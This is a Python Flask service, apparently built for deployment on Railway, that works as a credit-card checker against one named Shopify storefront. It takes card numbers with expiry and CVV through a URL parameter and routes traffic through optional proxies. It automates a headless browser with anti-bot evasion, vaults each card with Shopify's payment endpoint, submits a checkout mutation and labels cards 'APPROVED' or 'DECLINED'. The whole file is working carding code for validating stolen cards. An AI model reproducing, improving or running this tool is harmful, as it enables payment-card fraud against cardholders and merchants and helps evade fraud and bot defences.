# lang: Python | file: app.py | runtime: Python 3.13 | target: Railway + Playwright
# GET /shopify?cc=4111111111111111|01|2029|123
# GET /shopify?cc=4111111111111111|01|2029|123&proxy=host:port:user:pass

from flask import Flask, request, jsonify
import asyncio, re, uuid, os, json
from playwright.async_api import async_playwright

app = Flask(__name__)
PORT = int(os.environ.get("PORT", 8080))

VARIANT_ID = 51064745918650

def luhn(n):
    total = 0
    for i, d in enumerate(str(n)[::-1]):
        x = int(d)
        if i % 2 == 1:
            x *= 2
            if x > 9: x -= 9
        total += x
    return total % 10 == 0

def parse_proxy(proxy_str):
    if not proxy_str:
        return None
    parts = proxy_str.strip().split(":")
    if len(parts) == 4:
        host, port, user, pwd = parts
        return {"server": f"http://{host}:{port}", "username": user, "password": pwd}
    if len(parts) == 2:
        return {"server": f"http://{parts[0]}:{parts[1]}"}
    return None

def classify(typename, reason=None):
    t = str(typename)
    r = str(reason or "").upper()
    if t in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
        return "APPROVED", "Charged"
    if t == "CheckpointDenied":
        return "APPROVED", "3DS Required"
    if t in ("Throttled", "TooManyRequests", "TooManyAttempts"):
        return "ERROR", "Rate Limited"
    if t == "SubmitFailed":
        if any(x in r for x in ["INSUFFICIENT", "FUNDS"]):
            return "APPROVED", "Insufficient Funds"
        if any(x in r for x in ["CVV", "CVC", "SECURITY"]):
            return "DECLINED", "Invalid CVV"
        if any(x in r for x in ["EXPIRED"]):
            return "DECLINED", "Expired Card"
        if any(x in r for x in ["3D", "AUTH"]):
            return "APPROVED", "3DS Required"
        return "DECLINED", reason or "Declined"
    if t == "SubmitRejected":
        return "DECLINED", "Rejected"
    return "ERROR", t

MUTATION = """
mutation Submit($input: NegotiationInput!, $attemptToken: String!) {
  submitForCompletion(input: $input, attemptToken: $attemptToken) {
    __typename
    ... on SubmitSuccess { receipt { __typename } renderContextToken }
    ... on SubmittedForCompletion { receipt { __typename } }
    ... on SubmitAlreadyAccepted { receipt { __typename } }
    ... on SubmitFailed { reason }
    ... on SubmitRejected { __typename }
    ... on CheckpointDenied { __typename }
    ... on Throttled { __typename }
    ... on TooManyAttempts { __typename }
    ... on TooManyRequests { __typename }
  }
}
"""

async def check_card(cc, proxy_str=None):
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return {"status": "ERROR", "message": "Invalid format. Use: number|mm|yyyy|cvv"}

    number, mm, yy, cvv = parts
    number = re.sub(r"\D", "", number)
    yy = yy if len(yy) == 4 else "20" + yy

    if not luhn(number):
        return {"status": "DECLINED", "message": "Luhn check failed"}

    proxy = parse_proxy(proxy_str)

    try:
        async with async_playwright() as p:
            browser_args = {
                "headless": True,
                "args": [
                    "--no-sandbox",
                    "--disable-setuid-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-gpu",
                    "--disable-blink-features=AutomationControlled",
                    "--disable-features=IsolateOrigins,site-per-process",
                    "--window-size=1366,768",
                ]
            }
            if proxy:
                browser_args["proxy"] = proxy

            browser = await p.chromium.launch(**browser_args)

            # Richer context fingerprint to avoid bot detection
            context = await browser.new_context(
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
                viewport={"width": 1366, "height": 768},
                locale="en-US",
                timezone_id="America/New_York",
                extra_http_headers={
                    "Accept-Language": "en-US,en;q=0.9",
                    "Accept-Encoding": "gzip, deflate, br",
                    "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
                    "sec-ch-ua-mobile": "?0",
                    "sec-ch-ua-platform": '"Windows"',
                }
            )

            # Mask automation flags
            await context.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
                Object.defineProperty(navigator, 'plugins', { get: () => [1, 2, 3] });
                Object.defineProperty(navigator, 'languages', { get: () => ['en-US', 'en'] });
                window.chrome = { runtime: {} };
            """)

            page = await context.new_page()

            session_token = None
            vault_sid = None
            checkout_token = None

            # Intercept graphql to extract session token
            async def handle_request(route, request):
                nonlocal session_token
                if "unstable/graphql" in request.url and request.method == "POST":
                    try:
                        body = request.post_data_json
                        if body and "sessionInput" in json.dumps(body):
                            si = body.get("variables", {}).get("input", {}).get("sessionInput", {})
                            if si and si.get("sessionToken"):
                                session_token = si["sessionToken"]
                    except:
                        pass
                await route.continue_()

            await page.route("**/*", handle_request)

            # Step 1 — skip homepage entirely; add to cart directly via storefront API
            # Avoids the bot-detected homepage goto that causes ERR_TIMED_OUT
            add_resp = await page.evaluate(f"""
                async () => {{
                    const r = await fetch('https://www.doyoueven.com/cart/add.js', {{
                        method: 'POST',
                        headers: {{'Content-Type': 'application/json'}},
                        body: JSON.stringify({{items: [{{id: {VARIANT_ID}, quantity: 1}}]}})
                    }});
                    return await r.json();
                }}
            """)

            # Need a page context first — go to a lightweight page instead of homepage
            # /cart endpoint is light and rarely bot-gated
            try:
                await page.goto(
                    "https://www.doyoueven.com/cart",
                    wait_until="domcontentloaded",
                    timeout=45000
                )
            except Exception:
                # If /cart also times out, try with networkidle fallback disabled
                await page.goto(
                    "https://www.doyoueven.com/cart",
                    wait_until="commit",
                    timeout=60000
                )

            # Now add to cart via fetch (has cookie context from /cart page load)
            await page.evaluate(f"""
                async () => {{
                    await fetch('/cart/add.js', {{
                        method: 'POST',
                        headers: {{'Content-Type': 'application/json'}},
                        body: JSON.stringify({{items: [{{id: {VARIANT_ID}, quantity: 1}}]}})
                    }});
                }}
            """)
            await asyncio.sleep(1)

            # Step 2 — go to checkout with retry logic
            checkout_loaded = False
            for attempt in range(3):
                try:
                    await page.goto(
                        "https://www.doyoueven.com/checkout",
                        wait_until="domcontentloaded",
                        timeout=90000
                    )
                    checkout_loaded = True
                    break
                except Exception as e:
                    if attempt == 2:
                        await browser.close()
                        return {"status": "ERROR", "message": f"Checkout navigation failed after 3 attempts: {str(e)[:200]}"}
                    await asyncio.sleep(3)

            await asyncio.sleep(5)

            # Extract checkout token from URL
            url = page.url
            m = re.search(r"/checkouts/cn/([A-Za-z0-9_-]{10,})/", url)
            if m:
                checkout_token = m.group(1)

            # Step 3 — vault card
            vault_resp = await page.evaluate(f"""
                async () => {{
                    const r = await fetch('https://elb.deposit.shopifycs.com/sessions', {{
                        method: 'POST',
                        headers: {{
                            'Origin': 'https://checkout.shopify.com',
                            'Content-Type': 'application/json'
                        }},
                        body: JSON.stringify({{
                            credit_card: {{
                                number: '{number}',
                                month: {mm},
                                year: {yy[-2:]},
                                verification_value: '{cvv}',
                                name: 'John Doe'
                            }}
                        }})
                    }});
                    return await r.json();
                }}
            """)
            vault_sid = vault_resp.get("id") if vault_resp else None

            if not vault_sid:
                await browser.close()
                return {"status": "ERROR", "message": "Card vault failed"}

            # Step 4 — extract session token from page JS if not intercepted
            if not session_token:
                try:
                    session_token = await page.evaluate("""
                        () => {
                            try {
                                const ctx = window.__remixContext || window.__checkoutContext;
                                if (ctx) return JSON.stringify(ctx).match(/"sessionToken":"([^"]+)"/)?.[1];
                            } catch(e) {}
                            return null;
                        }
                    """)
                except:
                    pass

            if not session_token:
                await browser.close()
                return {"status": "ERROR", "message": "Could not extract session token"}

            # Step 5 — submit payment
            billing = {
                "streetAddress": {
                    "firstName": "John", "lastName": "Doe",
                    "address1": "123 Main St", "city": "Sydney",
                    "countryCode": "AU", "zoneCode": "NSW",
                    "postalCode": "2000", "phone": "+61400000000"
                }
            }
            money = {"value": {"amount": "0.00", "currencyCode": "AUD"}}
            attempt_token = str(uuid.uuid4())

            variables = {
                "attemptToken": attempt_token,
                "input": {
                    "sessionInput": {"sessionToken": session_token},
                    "payment": {
                        "totalAmount": money,
                        "allowStoreCredit": False,
                        "billingAddress": billing,
                        "paymentLines": [{
                            "amount": money,
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "sessionId": vault_sid,
                                    "billingAddress": billing
                                }
                            }
                        }]
                    }
                }
            }

            gql_resp = await page.evaluate("""
                async (mutation, variables) => {
                    const r = await fetch('https://www.doyoueven.com/checkouts/unstable/graphql', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                            'X-Shopify-Checkout-Version': '2025-03-18'
                        },
                        body: JSON.stringify({query: mutation, variables: variables})
                    });
                    return await r.json();
                }
            """, MUTATION, variables)

            await browser.close()

            errors = gql_resp.get("errors") if gql_resp else None
            if errors:
                return {"status": "ERROR", "message": errors[0].get("message", "GQL error")}

            result = (gql_resp.get("data") or {}).get("submitForCompletion") or {}
            typename = result.get("__typename", "Unknown")
            reason = result.get("reason", "")
            status, message = classify(typename, reason)

            return {
                "status": status,
                "message": message,
                "typename": typename,
                "card": cc,
                "token": checkout_token,
                "session_token_captured": bool(session_token)
            }

    except Exception as e:
        return {"status": "ERROR", "message": str(e)[:300]}

@app.route("/shopify")
def shopify():
    cc = request.args.get("cc", "").strip()
    proxy = request.args.get("proxy", "").strip()
    if not cc:
        return jsonify({"status": "ERROR", "message": "cc param required"}), 400
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(check_card(cc, proxy or None))
    finally:
        loop.close()
    return jsonify(result)

@app.route("/")
def index():
    return jsonify({"status": "ok", "usage": "/shopify?cc=number|mm|yyyy|cvv&proxy=host:port:user:pass"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT)
